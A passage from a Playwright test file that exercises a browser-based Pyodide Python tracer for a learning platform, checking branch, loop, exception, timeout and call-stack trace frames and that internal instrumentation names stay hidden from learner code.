    .map((f: any) => f.controlFlow.iteration);
  expect(innerIters).toEqual([1, 2, 3, 1, 2, 3]);

  // 3. PHASEB-C12-BRANCH: comment gap, inline if, and call-in-condition all report accurate branchTaken & condition
  const gapBranch = r.branchGap.visualTrace.frames.find((f: any) => f.eventKind === 'branch');
  expect(gapBranch?.controlFlow?.branchTaken).toBe(true);
  const inlineBranch = r.branchInline.visualTrace.frames.find((f: any) => f.eventKind === 'branch');
  expect(inlineBranch?.controlFlow?.branchCondition).toBe('n > 3');
  expect(inlineBranch?.controlFlow?.branchTaken).toBe(true);
  const callBranch = r.branchCall.visualTrace.frames.find((f: any) => f.eventKind === 'branch');
  expect(callBranch?.controlFlow?.branchTaken).toBe(true);

  // 4. PHASEB-C12-EXC: raising function never emits 'return' ("returned None"), error frame carries line 2
  expect(r.errInFn.ok).toBe(false);
  expect(r.errInFn.visualTrace.frames.some((f: any) => f.eventKind === 'return')).toBe(false);
  const errFrame = r.errInFn.visualTrace.frames.find((f: any) => f.eventKind === 'error');
  expect(errFrame?.line).toBe(2);

  // 5. PHASEB-C12-ACADEMY & PHASEB-C12-INTEGRITY: validation works, consoleOutput clean, large valid program stays ok:true, evidenceTrust formative-untrusted
  expect(r.academyVal.ok).toBe(true);
  expect(r.academyVal.passed).toBe(true);
  expect(r.academyVal.output.trim()).toBe('6');
  expect(r.academyVal.consoleOutput ?? '').not.toContain('__GAM_VEX_');
  expect(r.academyVal.visualTrace.evidenceTrust).toBe('formative-untrusted');
  expect(r.largeOk.ok).toBe(true);
  expect(r.largeOk.visualTrace.status).toBe('truncated');
  expect(r.largeOk.visualTrace.frames.length).toBeGreaterThan(20);

  // 6. PHASEB-C12-PARTIAL: timeout preserves partial frames instead of losing all execution history
  expect(r.timeoutRes.ok).toBe(false);
  expect(r.timeoutRes.timedOut).toBe(true);
  expect(r.timeoutRes.visualTrace.status).toBe('timed-out');
  expect(r.timeoutRes.visualTrace.frames.length).toBeGreaterThan(10);
});

test('Phase B CX-03 real Pyodide oracle: inline/multiline/side-effect branches (CX03-01), nested exception stack/locals (CX03-05), and zero-leak console transport (CX03-06)', async ({ page }) => {
  test.slow();
  const r = await page.evaluate(async () => {
    const PR = (window as any).PR;
    const inlineMutate = await PR.runPython('x = 1\nif x == 1: x = 2\nprint(x)\n', { captureTrace: true, timeoutMs: 30_000 });
    const inlineCall = await PR.runPython('def pos(n):\n    return n > 0\nif pos(4): k = 1\nprint(k)\n', { captureTrace: true, timeoutMs: 30_000 });
    const inlineFalse = await PR.runPython('x = 0\nif x: x = 2\nprint(x)\n', { captureTrace: true, timeoutMs: 30_000 });
    const multiline = await PR.runPython('x = 2\nif (x > 1 and\n    x < 3):\n    y = 4\nprint(y)\n', { captureTrace: true, timeoutMs: 30_000 });
    const inlinePrint = await PR.runPython('if True: print(5)\n', { captureTrace: true, timeoutMs: 30_000 });
    const sideEffect = await PR.runPython('calls = 0\ndef chk():\n    global calls\n    calls += 1\n    return True\nif chk():\n    z = 9\nprint(calls, z)\n', { captureTrace: true, timeoutMs: 30_000 });
    const nestedErr = await PR.runPython('def f(a):\n    return 10 / a\ndef g(b):\n    return f(b)\nr = g(0)\n', { captureTrace: true, timeoutMs: 30_000 });
    const caughtErr = await PR.runPython('def f(x):\n    try:\n        return 1 // x\n    except ZeroDivisionError:\n        return 7\nr = f(0)\nprint(r)\n', { captureTrace: true, timeoutMs: 30_000 });
    const frameRef = await PR.runPython("import sys\nw = sys._getframe(0).f_back.f_back.f_locals\nfr = w['_frames']\nx = 1\n", { captureTrace: true, timeoutMs: 30_000 });
    return { inlineMutate, inlineCall, inlineFalse, multiline, inlinePrint, sideEffect, nestedErr, caughtErr, frameRef };
  });

  // 1. CX03-01: Actual branch outcomes recorded once without re-evaluation
  expect(r.inlineMutate.output.trim()).toBe('2');
  expect(r.inlineMutate.visualTrace.frames.find((f: any) => f.eventKind === 'branch')?.controlFlow?.branchTaken).toBe(true);

  expect(r.inlineCall.output.trim()).toBe('1');
  expect(r.inlineCall.visualTrace.frames.find((f: any) => f.eventKind === 'branch')?.controlFlow?.branchTaken).toBe(true);

  expect(r.inlineFalse.output.trim()).toBe('0');
  expect(r.inlineFalse.visualTrace.frames.find((f: any) => f.eventKind === 'branch')?.controlFlow?.branchTaken).toBe(false);

  expect(r.multiline.output.trim()).toBe('4');
  expect(r.multiline.visualTrace.frames.find((f: any) => f.eventKind === 'branch')?.controlFlow?.branchTaken).toBe(true);

  expect(r.inlinePrint.output.trim()).toBe('5');
  const printBr = r.inlinePrint.visualTrace.frames.find((f: any) => f.eventKind === 'branch');
  expect(printBr?.controlFlow?.branchTaken).toBe(true);
  expect(printBr?.stdoutDelta).toContain('5');

  // Side-effect predicate executed EXACTLY ONCE (calls == 1, never re-evaluated!)
  expect(r.sideEffect.output.trim()).toBe('1 9');
  expect(r.sideEffect.visualTrace.frames.find((f: any) => f.eventKind === 'branch')?.controlFlow?.branchTaken).toBe(true);

  // 2. CX03-05: Nested exception preserves failing line 2, f's local a=0, and full stack ['<module>', 'g', 'f']
  expect(r.nestedErr.ok).toBe(false);
  const errFrame = r.nestedErr.visualTrace.frames.find((f: any) => f.eventKind === 'error');
  expect(errFrame?.line).toBe(2);
  expect(errFrame?.locals.find((v: any) => v.name === 'a')?.valuePreview).toBe('0');
  expect(errFrame?.callStack.map((s: any) => s.fnName)).toEqual(['<module>', 'g', 'f']);
  expect(r.nestedErr.visualTrace.frames.some((f: any) => f.eventKind === 'return')).toBe(false);

  // Caught exception recovers cleanly with r=7 and no error frame
  expect(r.caughtErr.ok).toBe(true);
  expect(r.caughtErr.output.trim()).toBe('7');
  expect(r.caughtErr.visualTrace.status).toBe('complete');

  // 3. CX03-06: No-print frame-reference program emits ZERO bytes in output and consoleOutput
  expect(r.frameRef.output).toBe('');
  expect(r.frameRef.consoleOutput ?? '').toBe('');
});

test('Phase B C-13 real Pyodide regression: exception attribution survives bare re-raise, finally, with-statement and keeps genuine returns (C13-02)', async ({ page }) => {
  test.slow();
  const run = (src: string) =>
    page.evaluate(async (s) => {
      const x = await (window as any).PR.runPython(s, { captureTrace: true, timeoutMs: 30_000 });
      return { ok: x.ok, frames: x.visualTrace.frames.map((f: any) => ({ line: f.line, kind: f.eventKind, stack: (f.callStack || []).map((c: any) => c.fnName) })) };
    }, src);
  const cases: [string, string, number, string[]][] = [
    ['bare re-raise', 'def f():\n    try:\n        1 / 0\n    except ZeroDivisionError:\n        raise\nf()\n', 3, ['<module>', 'f']],
    ['finally propagates', 'def f():\n    try:\n        1 / 0\n    finally:\n        z = 5\nf()\n', 3, ['<module>', 'f']],
    ['re-raise via caller g', 'def f():\n    try:\n        1 / 0\n    except ZeroDivisionError:\n        raise\ndef g():\n    f()\ng()\n', 3, ['<module>', 'g', 'f']],
    ['with statement', 'class C:\n    def __enter__(self):\n        return self\n    def __exit__(self, a, b, c):\n        return False\ndef f():\n    with C():\n        1 / 0\nf()\n', 8, ['<module>', 'f']],
    ['new exception in handler', 'def f():\n    try:\n        1 / 0\n    except ZeroDivisionError:\n        y = 2\n        raise KeyError("k")\nf()\n', 6, ['<module>', 'f']],
  ];
  for (const [name, src, line, stack] of cases) {
    const r = await run(src);
    expect(r.ok, name).toBe(false);
    const err = r.frames[r.frames.length - 1];
    expect(err.kind, name).toBe('error');
    expect(err.line, name).toBe(line);
    expect(err.stack, name).toEqual(stack);
    // no fictitious return frame for a function that is unwinding with the exception
    expect(r.frames.filter((f: any) => f.kind === 'return' && f.stack.includes('f') && f.stack[f.stack.length - 1] === 'f').length, name).toBe(0);
  }
  // genuine return frames must still appear: g returns 3 normally and only afterwards the module divides by zero
  const legit = await run('def g():\n    return 3\nx = g() / 0\n');
  expect(legit.frames.some((f: any) => f.kind === 'return' && f.stack[f.stack.length - 1] === 'g')).toBe(true);
  expect(legit.frames[legit.frames.length - 1].kind).toBe('error');
  expect(legit.frames[legit.frames.length - 1].stack).toEqual(['<module>']);

  // Variant 7: nested finally + inner function re-raise preserves innermost failing line & full stack
  const nestedFinally = await run('def inner():\n    try:\n        1 / 0\n    finally:\n        cleaned = True\ndef outer():\n    try:\n        inner()\n    except ZeroDivisionError:\n        raise\nouter()\n');
  expect(nestedFinally.ok).toBe(false);
  expect(nestedFinally.frames[nestedFinally.frames.length - 1].kind).toBe('error');
  expect(nestedFinally.frames[nestedFinally.frames.length - 1].line).toBe(3);
  expect(nestedFinally.frames[nestedFinally.frames.length - 1].stack).toEqual(['<module>', 'outer', 'inner']);

  // Variant 8: with-statement that suppresses exception (__exit__ returns True) completes cleanly with no error frame
  const withSuppress = await run('class Suppress:\n    def __enter__(self):\n        return self\n    def __exit__(self, a, b, c):\n        return True\ndef f():\n    with Suppress():\n        1 / 0\n    return 42\nres = f()\n');
  expect(withSuppress.ok).toBe(true);
  expect(withSuppress.frames.some((f: any) => f.kind === 'error')).toBe(false);
});

test('Phase B H-04 real Pyodide regression: plain vs traced __name__ == "__main__" consistency (C13-03) and _gam_vex_br hidden from globals()/dir() (C13-04)', async ({ page }) => {
  test.slow();
  const r = await page.evaluate(async () => {
    const PR = (window as any).PR;
    const mainProgram = 'def greet():\n    print("MAIN_OK")\nprint(__name__)\nif __name__ == "__main__":\n    greet()\n';
    const plain = await PR.runPython(mainProgram, { captureTrace: false, timeoutMs: 30_000 });
    const traced = await PR.runPython(mainProgram, { captureTrace: true, timeoutMs: 30_000 });

    const globalsProgram = [
      'x = 5',
      'if x > 3:',
      '    y = x * 2',
      'print("in_globals=" + str("_gam_vex_br" in globals()))',
      'print("in_dir=" + str("_gam_vex_br" in dir()))',
      'print("y=" + str(y))',
    ].join('\n') + '\n';
    const tracedGlobals = await PR.runPython(globalsProgram, { captureTrace: true, timeoutMs: 30_000 });
    return { plain, traced, tracedGlobals };
  });

  // C13-03: Identical __name__ and output in plain Run and traced Run
  expect(r.plain.ok, r.plain.error).toBe(true);
  expect(r.traced.ok, r.traced.error).toBe(true);
  expect(r.plain.output.trim()).toBe('__main__\nMAIN_OK');
  expect(r.traced.output.trim()).toBe('__main__\nMAIN_OK');
  expect(r.traced.output.trim()).toBe(r.plain.output.trim());

  // C13-04: _gam_vex_br is NOT exposed in globals() or dir() or learner variable frames, yet branch tracing still works
  expect(r.tracedGlobals.ok, r.tracedGlobals.error).toBe(true);
  expect(r.tracedGlobals.output.trim()).toBe('in_globals=False\nin_dir=False\ny=10');
  const brFrame = r.tracedGlobals.visualTrace.frames.find((f: any) => f.eventKind === 'branch');
  expect(brFrame?.controlFlow?.branchTaken).toBe(true);
  for (const frame of r.tracedGlobals.visualTrace.frames) {
    const names = [...(frame.globals || []), ...(frame.locals || [])].map((v: any) => v.name);
    expect(names).not.toContain('_gam_vex_br');
  }
});